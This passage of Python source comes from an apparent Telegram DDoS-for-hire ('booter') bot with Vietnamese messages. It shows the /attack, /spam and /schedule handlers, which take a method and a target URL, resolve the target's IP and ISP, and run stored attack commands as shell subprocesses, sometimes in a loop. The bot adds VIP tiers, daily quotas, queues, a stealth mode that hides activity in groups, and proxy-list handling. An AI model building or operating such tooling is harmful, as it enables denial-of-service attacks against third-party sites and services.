            await update.message.reply_text(_quota_exhausted_text(user_id), parse_mode='HTML')
        except Exception:
            pass
        return

    log_attack(user_id, username, url, method_name, attack_time)

    if not is_stealth or is_private:
        try:
            msg = await update.message.reply_text(
                "🔥 <b>AUTO SPAM</b>\n\n"
                f"🎯 Target : {escape(url)}\n"
                f"🔥 Method : <b>{escape(method_name.upper())}</b>\n"
                f"⏱ Mỗi phát: <b>{attack_time}s</b>\n"
                f"💤 Nghỉ   : <b>{get_user_cooldown(user_id)}s</b>\n\n"
                "🛑 Dùng /stopspam để dừng",
                parse_mode='HTML'
            )
            asyncio.create_task(auto_delete(msg, 15))
        except Exception:
            pass

    task = asyncio.create_task(run_spam_loop(
        command, update, method_name, context, user_id, url, attack_time,
        ip, isp_info, username, is_private
    ))
    looping_tasks[user_id] = {'task': task, 'target': url}


async def _process_queue_once():
    if not attack_queue:
        return

    for job in list(attack_queue):
        if job not in attack_queue:
            continue
        user_id = job['user_id']
        if not get_bot_state() and not is_admin(user_id):
            continue

        method = get_all_methods().get(job['method_name'])
        if not method:
            attack_queue.remove(job)
            await _notify_queued_job(
                job, f"❌ <b>Đã hủy Q{job['seq']}</b>\nMethod <b>{escape(job['method_name'])}</b> không còn tồn tại."
            )
            continue

        if not method.get('enabled', 1):
            attack_queue.remove(job)
            await _notify_queued_job(
                job, f"⏸ <b>Đã hủy Q{job['seq']}</b>\nMethod đang tắt."
            )
            continue

        cfg = get_vip_config(user_id)
        is_vip = cfg is not None
        if method.get('visibility') == 'VIP' and not is_admin(user_id) and not is_vip:
            attack_queue.remove(job)
            await _notify_queued_job(
                job, f"🔒 <b>Đã hủy Q{job['seq']}</b>\nBạn không còn quyền dùng method VIP này."
            )
            continue

        if job['kind'] == 'spam':
            if not is_admin(user_id):
                if not is_vip:
                    attack_queue.remove(job)
                    await _notify_queued_job(job, f"🔒 <b>Đã hủy Q{job['seq']}</b>\nCần VIP để chạy Auto Spam.")
                    continue
                if not cfg['can_spam']:
                    attack_queue.remove(job)
                    await _notify_queued_job(job, f"🚫 <b>Đã hủy Q{job['seq']}</b>\nGói của bạn không có quyền Auto Spam.")
                    continue

        if not has_quota(user_id):
            attack_queue.remove(job)
            await _notify_queued_job(
                job, f"🎫 <b>Đã hủy Q{job['seq']}</b>\nHết quota hôm nay."
            )
            continue

        if user_id in looping_tasks:
            if job['kind'] == 'spam' and job.get('replace_spam'):
                looping_tasks[user_id]['task'].cancel()
                looping_tasks.pop(user_id, None)
                continue
            else:
                attack_queue.remove(job)
                await _notify_queued_job(
                    job, f"🔄 <b>Đã hủy Q{job['seq']}</b>\nBạn đang chạy Auto Spam khác."
                )
                continue

        if not is_admin(user_id):
            if get_global_running_count() >= get_global_max_concurrent():
                continue
            max_slots = cfg['max_concurrent'] if cfg else int(get_system_setting("member_max_concurrent", "1"))
            if get_running_tasks_count(user_id) >= max_slots:
                continue
            if job['kind'] == 'attack':
                cd = get_user_cooldown(user_id)
                if time.time() - user_cooldowns.get(user_id, 0) < cd:
                    continue

        attack_queue.remove(job)
        if not job.get('ip'):
            try:
                ip, isp_info = await lay_ip_va_isp(job['url'])
                job['ip'] = ip or 'N/A'
                job['isp_info'] = isp_info or {}
            except Exception:
                job['ip'] = 'N/A'
        kind_label = "Auto Spam" if job['kind'] == 'spam' else "Tấn công"
        await _notify_queued_job(
            job,
            f"🚀 <b>Đã đến lượt Q{job['seq']}</b>\n"
            f"📋 {kind_label} · {escape(job['method_name'].upper())} · {job['attack_time']}s"
        )

        if job['kind'] == 'attack':
            await _start_attack_job(
                job['update'], job['context'], user_id, job['username'],
                job['method_name'], job['command'], job['url'], job['attack_time'],
                job['ip'], job['isp_info'], job['is_stealth'], job['is_private']
            )
        else:
            await _start_spam_job(
                job['update'], job['context'], user_id, job['username'],
                job['method_name'], job['command'], job['url'], job['attack_time'],
                job['ip'], job['isp_info'], job['is_stealth'], job['is_private']
            )
        return


async def _queue_worker():
    logger.info("⏳ Queue worker started")
    while True:
        try:
            await _process_queue_once()
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.error(f"Queue worker error: {e}")
        await asyncio.sleep(2)


@rate_limit_decorator(max_per_sec=3)
async def tao_choi(update, context):
    if await check_private_block(update): return
    user_id = update.message.from_user.id
    is_stealth = get_stealth_mode()
    is_private = update.message.chat.type == 'private'

    async def reply_error(text):
        if not is_stealth or is_private:
            msg = await update.message.reply_text(text, parse_mode='HTML')
            asyncio.create_task(auto_delete(msg, 15))

    if not get_bot_state() and not is_admin(user_id):
        return await reply_error("❌ <b>Hệ thống đang bảo trì!</b>")

    allowed_groups = [r[0] for r in db_query('SELECT group_id FROM groups_allowed', fetch=True)]
    if not is_private and update.message.chat.id not in allowed_groups and not is_admin(user_id):
        return await reply_error("🚫 <b>Nhóm chưa được cấp phép.</b>")

    vip_cfg = get_vip_config(user_id)
    is_u_vip = vip_cfg is not None

    if not is_admin(user_id):
        if user_id in looping_tasks:
            return await reply_error("🔄 <b>Đang ở chế độ Auto Spam!</b>")
        dynamic_cooldown = get_user_cooldown(user_id)
        time_passed = time.time() - user_cooldowns.get(user_id, 0)
        if time_passed < dynamic_cooldown:
            return await reply_error(f"❄️ <b>Vui lòng đợi {int(dynamic_cooldown - time_passed)}s</b>")

    if len(context.args) < 2:
        return await reply_error("⚠️ <b>Cú pháp:</b> /attack [method] [url] [time]")

    method_name, url = context.args[0], context.args[1]

    is_dry_run = '--dry-run' in context.args
    args_clean = [a for a in context.args if a != '--dry-run']

    methods_data = get_all_methods()
    if method_name not in methods_data:
        return await reply_error("❌ <b>Method không tồn tại!</b>")

    method = methods_data[method_name]

    if not method.get('enabled', 1):
        return await reply_error("⏸ <b>Method này đang tắt!</b>")

    if method.get('visibility') == 'VIP' and not is_admin(user_id) and not is_u_vip:
        return await reply_error("🔒 <b>Method này chỉ dành cho VIP!</b>")

    if is_blacklisted(url):
        return await reply_error("🛡️ <b>Mục tiêu trong Blacklist!</b>")

    ip, isp_info = await lay_ip_va_isp(url)
    if not ip:
        return await reply_error("🌐 <b>Lỗi DNS!</b>")

    attack_time = method['time']
    if len(args_clean) > 2:
        try: attack_time = int(args_clean[2])
        except ValueError: pass

    method_max = int(method.get('max_time') or 0)
    if method_max > 0 and attack_time > method_max:
        attack_time = method_max

    if not is_admin(user_id) and not is_u_vip:
        sys_global_max_time = int(get_system_setting("member_global_max_time", 60))
        if attack_time > sys_global_max_time: attack_time = sys_global_max_time

    if not is_admin(user_id) and is_u_vip:
        if attack_time > vip_cfg['max_time']:
            attack_time = vip_cfg['max_time']

    username = update.message.from_user.username or update.message.from_user.full_name

    if is_dry_run:
        return await update.message.reply_text(
            "🔍 <b>Xem trước tấn công</b>\n\n"
            f"🎯 URL    : {escape(url)}\n"
            f"🖥 IP    : {ip}\n"
            f"📡 ISP   : {escape(isp_info.get('isp', 'N/A'))}\n"
            f"🔥 Method: <b>{method_name.upper()}</b>\n"
            f"⏱ Time  : <b>{attack_time}s</b>\n\n"
            "💡 <i>Bỏ --dry-run để chạy thật</i>",
            parse_mode='HTML'
        )

    if not has_quota(user_id):
        return await reply_error(_quota_exhausted_text(user_id))

    cmd = method['command'].replace(method['url'], url).replace(str(method['time']), str(attack_time))

    if not is_admin(user_id):
        global_max = get_global_max_concurrent()
        global_now = get_global_running_count()
        user_max_concurrent = vip_cfg['max_concurrent'] if is_u_vip else int(get_system_setting("member_max_concurrent", "1"))
        if global_now >= global_max or get_running_tasks_count(user_id) >= user_max_concurrent:
            await _enqueue_job(
                update, context, 'attack', user_id, username, method_name, cmd,
                url, attack_time, ip, isp_info, is_u_vip
            )
            return

    await _start_attack_job(
        update, context, user_id, username, method_name, cmd, url,
        attack_time, ip, isp_info, is_stealth, is_private
    )


# ═══════════════════════════════════════════════════════════════
#                    🔄 AUTO SPAM
# ═══════════════════════════════════════════════════════════════

@rate_limit_decorator(max_per_sec=3)
async def bat_spam(update, context):
    if await check_private_block(update): return
    user_id = update.message.from_user.id
    is_stealth = get_stealth_mode()
    is_private = update.message.chat.type == 'private'

    async def reply_error(text):
        if not is_stealth or is_private:
            msg = await update.message.reply_text(text, parse_mode='HTML')
            asyncio.create_task(auto_delete(msg, 15))

    if not get_bot_state() and not is_admin(user_id):
        return await reply_error("❌ <b>Hệ thống đang bảo trì!</b>")

    allowed_groups = [r[0] for r in db_query('SELECT group_id FROM groups_allowed', fetch=True)]
    if not is_private and update.message.chat.id not in allowed_groups and not is_admin(user_id):
        return await reply_error("🚫 <b>Nhóm chưa được cấp phép.</b>")

    vip_cfg = get_vip_config(user_id)
    is_vip = vip_cfg is not None

    if not is_admin(user_id):
        if not is_vip: return await reply_error("🔒 <b>Yêu cầu VIP!</b>")
        if not vip_cfg['can_spam']: return await reply_error("🚫 <b>Không có quyền Auto Spam!</b>")

    if user_id in looping_tasks:
        return await reply_error("🔄 <b>Đang chạy!</b> Dùng /stopspam")
    if len(context.args) < 2:
        return await reply_error("⚠️ <b>Cú pháp:</b> /spam [method] [url] [time]")

    method_name, url = context.args[0], context.args[1]
    methods_data = get_all_methods()
    if method_name not in methods_data:
        return await reply_error("❌ <b>Method không tồn tại!</b>")

    method = methods_data[method_name]
    if not method.get('enabled', 1):
        return await reply_error("⏸ <b>Method này đang tắt!</b>")

    if method.get('visibility') == 'VIP' and not is_admin(user_id) and not is_vip:
        return await reply_error("🔒 <b>Method này chỉ dành cho VIP!</b>")

    if is_blacklisted(url):
        return await reply_error("🛡️ <b>Mục tiêu trong Blacklist!</b>")

    ip, isp_info = await lay_ip_va_isp(url)
    if not ip:
        return await reply_error("🌐 <b>Lỗi DNS!</b>")

    attack_time = method['time']
    if len(context.args) > 2:
        try: attack_time = int(context.args[2])
        except ValueError: pass

    method_max = int(method.get('max_time') or 0)
    if method_max > 0 and attack_time > method_max:
        attack_time = method_max

    if not is_admin(user_id) and not is_vip:
        sys_global_max_time = int(get_system_setting("member_global_max_time", 60))
        if attack_time > sys_global_max_time: attack_time = sys_global_max_time

    if not is_admin(user_id) and is_vip:
        if attack_time > vip_cfg['max_time']:
            attack_time = vip_cfg['max_time']

    cmd = method['command'].replace(method['url'], url).replace(str(method['time']), str(attack_time))
    username = update.message.from_user.username or update.message.from_user.full_name

    if not has_quota(user_id):
        return await reply_error(_quota_exhausted_text(user_id))

    if not is_admin(user_id):
        global_max = get_global_max_concurrent()
        global_now = get_global_running_count()
        user_max_concurrent = vip_cfg['max_concurrent'] if is_vip else int(get_system_setting("member_max_concurrent", "1"))
        if global_now >= global_max or get_running_tasks_count(user_id) >= user_max_concurrent:
            await _enqueue_job(
                update, context, 'spam', user_id, username, method_name, cmd,
                url, attack_time, ip, isp_info, is_vip
            )
            return

    await _start_spam_job(
        update, context, user_id, username, method_name, cmd, url,
        attack_time, ip, isp_info, is_stealth, is_private
    )


async def tat_spam(update, context):
    if await check_private_block(update): return
    user_id = update.message.from_user.id
    is_stealth = get_stealth_mode()
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private:
        return
    if user_id not in looping_tasks:
        if not is_stealth or is_private:
            await update.message.reply_text("❌ <b>Không có vòng lặp nào!</b>", parse_mode='HTML')
        return
    looping_tasks[user_id]['task'].cancel()
    del looping_tasks[user_id]
    if not is_stealth or is_private:
        await update.message.reply_text("✅ <b>Đã tắt AUTO SPAM.</b>", parse_mode='HTML')


def _stop_user_tasks(user_id):
    stopped = {'attacks': 0, 'spam': 0, 'queue': 0, 'scheduled': 0}

    for task in list(user_attack_tasks.get(user_id, ())):
        if not task.done():
            task.cancel()
            stopped['attacks'] += 1
    user_attack_tasks.pop(user_id, None)

    spam = looping_tasks.pop(user_id, None)
    if spam:
        try:
            spam['task'].cancel()
        except Exception:
            pass
        stopped['spam'] += 1

    for job in list(attack_queue):
        if job['user_id'] == user_id:
            attack_queue.remove(job)
            stopped['queue'] += 1

    for tid, info in list(scheduled_tasks.items()):
        if info.get('user_id') == user_id:
            try:
                info['task'].cancel()
            except Exception:
                pass
            scheduled_tasks.pop(tid, None)
            paused_tasks.pop(tid, None)
            db_query('DELETE FROM scheduled_jobs WHERE task_id=?', (tid,))
            stopped['scheduled'] += 1

    for tid, info in list(paused_tasks.items()):
        if info.get('user_id') == user_id:
            paused_tasks.pop(tid, None)
            db_query('DELETE FROM scheduled_jobs WHERE task_id=?', (tid,))
            stopped['scheduled'] += 1

    return stopped


async def _stop_user_remote_jobs(user_id):
    stopped = 0
    for jid, job in list(remote_pending_jobs.items()):
        if job['user_id'] == user_id:
            remote_pending_jobs.pop(jid, None)
            await _finish_remote_job(job, 'cancelled')
            stopped += 1
    for jid, job in list(remote_running_jobs.items()):
        if job['user_id'] == user_id and not job.get('cancelled'):
            job['cancelled'] = True
            stopped += 1
    return stopped


async def stop_command(update, context):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    user_id = update.message.from_user.id
    stopped = _stop_user_tasks(user_id)
    stopped['remote'] = await _stop_user_remote_jobs(user_id)
    if not any(stopped.values()):
        return await update.message.reply_text(
            "🛑 <b>Bạn không có task nào đang chạy.</b>", parse_mode='HTML'
        )

    await update.message.reply_text(
        "🛑 <b>Đã dừng toàn bộ task của bạn</b>\n\n"
        f"⚔️ Attack đang chạy: <b>{stopped['attacks']}</b>\n"
        f"🔄 Auto Spam: <b>{stopped['spam']}</b>\n"
        f"⏳ Task trong hàng đợi: <b>{stopped['queue']}</b>\n"
        f"⏰ Lịch hẹn: <b>{stopped['scheduled']}</b>\n"
        f"🖥 Worker: <b>{stopped['remote']}</b>\n\n"
        "<i>Dùng /attack để bắt đầu lại.</i>",
        parse_mode='HTML'
    )


async def run_spam_loop(command, update, method_name, context, user_id, url, attack_time, ip, isp_info, username, is_private):
    loop_count = 1
    process = None
    active_users[user_id] += 1
    try:
        try:
            while True:
                if loop_count > 1 and not is_admin(user_id):
                    if not has_quota(user_id):
                        try:
                            await context.bot.send_message(
                                chat_id=user_id,
                                text="⏹ <b>Auto Spam đã dừng</b>\n🎫 Hết quota hôm nay!",
                                parse_mode='HTML'
                            )
                        except Exception:
                            pass
                        break
                    log_attack(user_id, username, url, method_name, attack_time)

                try:
                    process = await asyncio.create_subprocess_shell(
                        command,
                        preexec_fn=os.setsid if os.name != 'nt' else None,
                        stdout=asyncio.subprocess.DEVNULL,
                        stderr=asyncio.subprocess.DEVNULL
                    )
                    try:
                        await asyncio.wait_for(process.communicate(), timeout=attack_time + 10)
                    except asyncio.TimeoutError:
                        try:
                            if os.name != 'nt':
                                os.killpg(os.getpgid(process.pid), signal.SIGKILL)
                            else:
                                process.kill()
                        except Exception:
                            pass
                except Exception as e:
                    logger.error(f"Spam loop error: {e}")

                loop_count += 1
                await asyncio.sleep(get_user_cooldown(user_id))

        except asyncio.CancelledError:
            if process:
                try:
                    if os.name != 'nt':
                        os.killpg(os.getpgid(process.pid), signal.SIGKILL)
                    else:
                        process.kill()
                except Exception:
                    pass
            return
    finally:
        active_users[user_id] -= 1
        if active_users[user_id] <= 0:
            del active_users[user_id]
        info = looping_tasks.get(user_id)
        if info and info.get('task') is asyncio.current_task():
            looping_tasks.pop(user_id, None)


# ═══════════════════════════════════════════════════════════════
#                    ⏰ SCHEDULE
# ═══════════════════════════════════════════════════════════════

async def dat_lich(update, context):
    if await check_private_block(update): return
    user_id = update.message.from_user.id
    is_stealth = get_stealth_mode()
    is_private = update.message.chat.type == 'private'

    async def reply_error(text):
        if not is_stealth or is_private:
            msg = await update.message.reply_text(text, parse_mode='HTML')
            asyncio.create_task(auto_delete(msg, 20))

    if not get_bot_state() and not is_admin(user_id):
        return await reply_error("❌ <b>Hệ thống đang bảo trì!</b>")

    allowed_groups = [r[0] for r in db_query('SELECT group_id FROM groups_allowed', fetch=True)]
    if not is_private and update.message.chat.id not in allowed_groups and not is_admin(user_id):
        return await reply_error("🚫 <b>Nhóm chưa được cấp phép.</b>")

    vip_cfg = get_vip_config(user_id)
    is_vip = vip_cfg is not None

    if not is_admin(user_id):
        user_max_concurrent = vip_cfg['max_concurrent'] if is_vip else int(get_system_setting("member_max_concurrent", "1"))
        scheduled_count = sum(1 for t in scheduled_tasks.values() if t.get('user_id') == user_id)
        if scheduled_count >= user_max_concurrent:
            return await reply_error(f"⚠️ <b>Bạn đã đặt tối đa {user_max_concurrent} lịch hẹn!</b>")

    if not is_admin(user_id):
        if not is_vip: return await reply_error("🔒 <b>Tính năng yêu cầu VIP.</b>")
        if not vip_cfg['can_schedule']: return await reply_error("🚫 <b>Chưa có quyền Đặt lịch!</b>")

    args = context.args
    is_schedule_spam = False
    if len(args) > 0 and args[0].lower() == 'spam':
        is_schedule_spam = True
        args = args[1:]

    if len(args) < 3:
        return await reply_error(
            "⚠️ <b>Cú pháp:</b>\n"
            "▸ /schedule HH:MM method url time\n"
            "▸ /schedule spam HH:MM method url time"
        )

    time_str, method_name, url = args[0], args[1], args[2]
    methods_data = get_all_methods()
    if method_name not in methods_data:
        return await reply_error("❌ <b>Method không tồn tại!</b>")

    method = methods_data[method_name]

    if not method.get('enabled', 1):
        return await reply_error("⏸ <b>Method này đang tắt!</b>")

    if method['visibility'] == 'VIP' and not is_admin(user_id) and not is_vip:
        return await reply_error("🔒 <b>Yêu cầu VIP!</b>")

    if is_schedule_spam and not is_admin(user_id) and is_vip and not vip_cfg['can_spam']:
        return await reply_error("🚫 <b>Không có quyền Auto Spam!</b>")

    attack_time = method['time']
    if len(args) > 3:
        try: attack_time = int(args[3])
        except ValueError: pass

    method_max = int(method.get('max_time') or 0)
    if method_max > 0 and attack_time > method_max:
        attack_time = method_max

    if not is_admin(user_id) and not is_vip:
        sys_global_max_time = int(get_system_setting("member_global_max_time", 60))
        if attack_time > sys_global_max_time: attack_time = sys_global_max_time

    if not is_admin(user_id) and is_vip:
        if attack_time > vip_cfg['max_time']:
            attack_time = vip_cfg['max_time']

    try:
        vn_tz = timezone('Asia/Ho_Chi_Minh')
        now = datetime.now(vn_tz)
        naive_target = datetime.strptime(time_str, "%H:%M").replace(year=now.year, month=now.month, day=now.day)
        target_time = vn_tz.localize(naive_target)
        if target_time <= now:
            target_time = target_time + timedelta(days=1)
        delay_seconds = (target_time - now).total_seconds()
    except ValueError:
        return await reply_error("⚠️ <b>Định dạng thời gian sai!</b>")

    if is_blacklisted(url):
        return await reply_error("🛡️ <b>Mục tiêu trong Blacklist!</b>")

    ip, isp_info = await lay_ip_va_isp(url)
    if not ip:
        return await reply_error("🌐 <b>Lỗi DNS!</b>")

    cmd = method['command'].replace(method['url'], url).replace(str(method['time']), str(attack_time))
    username = update.message.from_user.username or update.message.from_user.full_name

    task_id = ''.join(random.choices(string.ascii_uppercase + string.digits, k=6))
    loai_lich = "AUTO SPAM" if is_schedule_spam else "TẤN CÔNG"

    db_query('''INSERT INTO scheduled_jobs 
        (task_id, user_id, command, run_at, method, url, time, is_spam, chat_id, message_id, username)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)''',
        (task_id, user_id, cmd, target_time.strftime('%d-%m-%Y %H:%M'),
         method_name, url, attack_time, 1 if is_schedule_spam else 0,
         update.message.chat.id, update.message.message_id, username))

    await reply_error(
        "⏰ <b>Đặt lịch thành công</b>\n\n"
        f"📋 Loại     : <b>{loai_lich}</b>\n"
        f"⏰ Kích hoạt: {target_time.strftime('%H:%M | %d/%m')}\n"
        f"🎯 Target   : {escape(url)}\n"
        f"🔥 Method   : <b>{method_name.upper()}</b>\n"
        f"⏱ Time     : <b>{attack_time}s</b>\n\n"
        f"🆔 <b>Mã hủy</b>: {task_id}\n"
        f"💡 /delschedule {task_id} để hủy"
    )

    task = asyncio.create_task(run_scheduled_attack(
        delay_seconds, cmd, update, method_name, context, user_id, url,
        attack_time, ip, isp_info, username, is_private, task_id, is_schedule_spam
    ))
    scheduled_tasks[task_id] = {'task': task, 'user_id': user_id, 'target': url}


async def huy_lich(update, context):
    if await check_private_block(update): return
    user_id = update.message.from_user.id
    is_stealth = get_stealth_mode()
    is_private = update.message.chat.type == 'private'

    async def reply_error(text):
        if not is_stealth or is_private:
            msg = await update.message.reply_text(text, parse_mode='HTML')
            asyncio.create_task(auto_delete(msg, 15))

    if len(context.args) < 1:
        return await reply_error("⚠️ <b>Cú pháp:</b> /delschedule [Mã Task]")

    task_id = context.args[0].upper()

    if task_id not in scheduled_tasks:
        db_query('DELETE FROM scheduled_jobs WHERE task_id=?', (task_id,))
        return await reply_error("❌ <b>Không tìm thấy mã lịch!</b>")

    task_info = scheduled_tasks[task_id]

    if task_info['user_id'] != user_id and not is_admin(user_id):
        return await reply_error("🚫 <b>Không có quyền hủy lịch người khác!</b>")

    task_info['task'].cancel()
    del scheduled_tasks[task_id]
    db_query('DELETE FROM scheduled_jobs WHERE task_id=?', (task_id,))

    await reply_error(f"🗑 <b>Đã hủy lịch:</b> {task_id}")


async def run_scheduled_attack(delay, command, update, method_name, context, user_id, url, attack_time, ip, isp_info, username, is_private, task_id, is_schedule_spam):
    try:
        await asyncio.sleep(delay)
    except asyncio.CancelledError:
        return

    if task_id in scheduled_tasks: del scheduled_tasks[task_id]
    db_query('DELETE FROM scheduled_jobs WHERE task_id=?', (task_id,))

    current_stealth = get_stealth_mode()

    method_info = get_all_methods().get(method_name)
    if not method_info or not method_info.get('enabled', 1):
        try:
            await context.bot.send_message(
                chat_id=user_id,
                text=f"⏸ <b>Lịch hẹn {task_id} bị hủy</b>\nMethod đang tắt hoặc không còn tồn tại.",
                parse_mode='HTML'
            )
        except Exception:
            pass
        return

    if not is_admin(user_id) and not has_quota(user_id):
        try:
            await context.bot.send_message(
                chat_id=user_id,
                text=f"⚠️ <b>Lịch hẹn {task_id} bị hủy</b>\n🎫 Hết quota hôm nay!",
                parse_mode='HTML'
            )
        except Exception:
            pass
        return

    if not is_admin(user_id):
        global_max = get_global_max_concurrent()
        global_now = get_global_running_count()
        cfg = get_vip_config(user_id)
        max_slots = cfg['max_concurrent'] if cfg else int(get_system_setting("member_max_concurrent", "1"))
        if global_now >= global_max or get_running_tasks_count(user_id) >= max_slots:
            job = await _enqueue_job(
                update, context, 'spam' if is_schedule_spam else 'attack',
                user_id, username, method_name, command, url, attack_time,
                ip, isp_info, cfg is not None, notify=False,
                replace_spam=is_schedule_spam
            )
            if job:
                await _notify_queued_job(
                    job,
                    f"⏳ <b>Lịch hẹn {task_id} đã vào hàng đợi</b>\n"
                    f"📌 Vị trí: <b>#{attack_queue.index(job) + 1}</b>\n"
                    f"🎯 {escape(url)}\n"
                    f"🔥 <b>{escape(method_name.upper())}</b> · {attack_time}s\n\n"
                    "💡 Xem/hủy trong 📋 <b>Task của tôi</b> hoặc dùng /tasks"
                )
            elif not current_stealth or is_private:
                await _send_chat(
                    context, update.message.chat.id,
                    f"⚠️ <b>Lịch hẹn {task_id} bị hủy</b>\nHàng đợi của bạn đã đầy."
                )
            return

    log_attack(user_id, username, url, method_name, attack_time)

    dashboard = (
        f"⏰ <b>{'AUTO SPAM' if is_schedule_spam else 'THEO LỊCH'}</b>\n\n"
        f"👤 {escape(username)}\n🎯 {escape(url)}\n"
        f"🔥 {escape(method_name.upper())}\n⏱ {attack_time}s"
    )

    if current_stealth and not is_private:
        for admin in ORIGINAL_ADMINS:
            try:
                await context.bot.send_message(chat_id=admin, text=dashboard, parse_mode='HTML')
            except Exception:
                pass
    else:
        try:
            await update.message.reply_text(dashboard, parse_mode='HTML')
        except Exception:
            pass

    if is_schedule_spam:
        if user_id in looping_tasks:
            looping_tasks[user_id]['task'].cancel()
        task = asyncio.create_task(run_spam_loop(command, update, method_name, context, user_id, url, attack_time, ip, isp_info, username, is_private))
        looping_tasks[user_id] = {'task': task, 'target': url}
    else:
        active_users[user_id] += 1
        await thuc_hien_tan_cong(command, update, method_name, context, user_id, current_stealth, is_private, attack_time)


class _RestoredMessage:
    def __init__(self, bot, chat_id, user_id, username, message_id=0):
        self._bot = bot
        self.chat = SimpleNamespace(id=chat_id, type='private' if chat_id > 0 else 'group')
        self.message_id = message_id or 0
        self.from_user = SimpleNamespace(
            id=user_id, username=username, first_name=username or '',
            full_name=username or ''
        )

    async def reply_text(self, text, **kwargs):
        return await self._bot.send_message(chat_id=self.chat.id, text=text, **kwargs)


class _RestoredUpdate:
    def __init__(self, message, user_id):
        self.message = message
        self.effective_message = message
        self.effective_user = SimpleNamespace(id=user_id)
        self.callback_query = None


async def load_pending_schedules(app):
    rows = db_query(
        'SELECT task_id, user_id, command, run_at, method, url, time, is_spam, chat_id, message_id, username '
        'FROM scheduled_jobs',
        fetch=True
    )
    if not rows:
        return

    vn_tz = timezone('Asia/Ho_Chi_Minh')
    now = datetime.now(vn_tz)
    context = SimpleNamespace(bot=app.bot)

    for r in rows:
        task_id, user_id, cmd, run_at, method, url, atk_time, is_spam, chat_id, message_id, username = r
        try:
            target = vn_tz.localize(datetime.strptime(run_at, '%d-%m-%Y %H:%M'))
            delay = (target - now).total_seconds()
            if delay < 0:
                db_query('DELETE FROM scheduled_jobs WHERE task_id=?', (task_id,))
                continue

            if not username:
                res = db_query(
                    'SELECT username FROM attack_logs WHERE user_id=? ORDER BY id DESC LIMIT 1',
                    (user_id,), fetch=True
                )
                username = (res[0][0] if res and res[0][0] else f'ID {user_id}')
            if not chat_id:
                chat_id = user_id
            is_private = chat_id > 0

            message = _RestoredMessage(app.bot, chat_id, user_id, username, message_id)
            fake_update = _RestoredUpdate(message, user_id)
            task = asyncio.create_task(run_scheduled_attack(
                delay, cmd, fake_update, method, context, user_id, url, atk_time,
                None, {}, username, is_private, task_id, bool(is_spam)
            ))
            scheduled_tasks[task_id] = {'task': task, 'user_id': user_id, 'target': url}
            logger.info(f"♻️ Restored schedule {task_id} (delay {int(delay)}s)")
        except Exception as e:
            logger.error(f"Load schedule error: {e}")
            db_query('DELETE FROM scheduled_jobs WHERE task_id=?', (task_id,))


# ═══════════════════════════════════════════════════════════════
#                    👑 ADMIN COMMANDS
# ═══════════════════════════════════════════════════════════════

async def vps_stats(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    cpu = psutil.cpu_percent(interval=0.5)
    ram = psutil.virtual_memory().percent
    disk = psutil.disk_usage('/').percent
    load = psutil.getloadavg()[0]
    def bar(p): return "▰" * int(p/10) + "▱" * (10 - int(p/10))

    await update.message.reply_text(
        "🖥 <b>Thống kê máy chủ</b>\n\n"
        f"⚙️ CPU : [{bar(cpu)}] <b>{cpu}%</b>\n"
        f"🧠 RAM : [{bar(ram)}] <b>{ram}%</b>\n"
        f"💾 Disk: [{bar(disk)}] <b>{disk}%</b>\n"
        f"🔋 Load: <b>{load:.2f}</b>\n\n"
        f"🕒 {get_thoi_gian_vn()}",
        parse_mode='HTML'
    )


async def sys_stats(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    total_users = db_query('SELECT COUNT(*) FROM joined_users', fetch=True)[0][0]
    total_attacks = db_query('SELECT COUNT(*) FROM attack_logs', fetch=True)[0][0]
    total_vips = db_query('SELECT COUNT(*) FROM vip_users', fetch=True)[0][0]
    total_methods = db_query('SELECT COUNT(*) FROM methods', fetch=True)[0][0]

    today = datetime.now(timezone('Asia/Ho_Chi_Minh')).strftime('%d-%m-%Y')
    today_res = db_query('SELECT attacks, unique_users FROM stats_daily WHERE date=?', (today,), fetch=True)
    today_attacks = today_res[0][0] if today_res else 0

    top_methods = db_query('SELECT method, COUNT(*) as c FROM attack_logs GROUP BY method ORDER BY c DESC LIMIT 5', fetch=True)
    top_users = db_query('SELECT username, COUNT(*) as c FROM attack_logs GROUP BY user_id ORDER BY c DESC LIMIT 5', fetch=True)

    uptime = str(timedelta(seconds=int(time.time() - START_TIME)))

    msg = (
        "📊 <b>Thống kê hệ thống</b>\n\n"
        f"👥 Tổng user    : <b>{total_users:,}</b>\n"
        f"💎 Tổng VIP     : <b>{total_vips:,}</b>\n"
        f"🧬 Tổng method  : <b>{total_methods:,}</b>\n"
        f"⚔️ Tổng attack  : <b>{total_attacks:,}</b>\n"
        f"⏱ Uptime        : <b>{uptime}</b>\n\n"
        f"🌐 <b>SLOTS HIỆN TẠI</b>\n"
        f"▸ Đang chạy: <b>{get_global_running_count()}/{get_global_max_concurrent()}</b>\n\n"
        f"📅 <b>HÔM NAY</b>\n▸ Attacks: <b>{today_attacks:,}</b>\n\n"
        "🔥 <b>TOP METHOD</b>\n"
    )
    for i, (m, c) in enumerate(top_methods, 1):
        msg += f"  {i}. <b>{m}</b> — {c}\n"

    msg += "\n👤 <b>TOP USER</b>\n"
    for i, (u, c) in enumerate(top_users, 1):
        msg += f"  {i}. <b>{escape(u or 'N/A')}</b> — {c}\n"

    await update.message.reply_text(msg, parse_mode='HTML')


async def danh_sach_proxy(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    try:
        txt_files = [f for f in os.listdir('.') if os.path.isfile(f) and f.endswith('.txt')]
        if not txt_files:
            return await update.message.reply_text("📭 <b>Không có file .txt!</b>", parse_mode='HTML')

        msg = "📂 <b>Danh sách Proxy</b>\n\n"
        for file in txt_files:
            try:
                with open(file, 'r', encoding='utf-8') as f:
                    line_count = sum(1 for line in f if line.strip())
                msg += f"📄 {file} → <b>{line_count:,}</b> proxies\n"
            except Exception:
                msg += f"📄 {file} → ❌ Lỗi đọc\n"

        await update.message.reply_text(msg, parse_mode='HTML')
    except Exception as e:
        await update.message.reply_text(f"❌ <b>Lỗi:</b> {escape(str(e))}", parse_mode='HTML')


async def tai_file_proxy(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
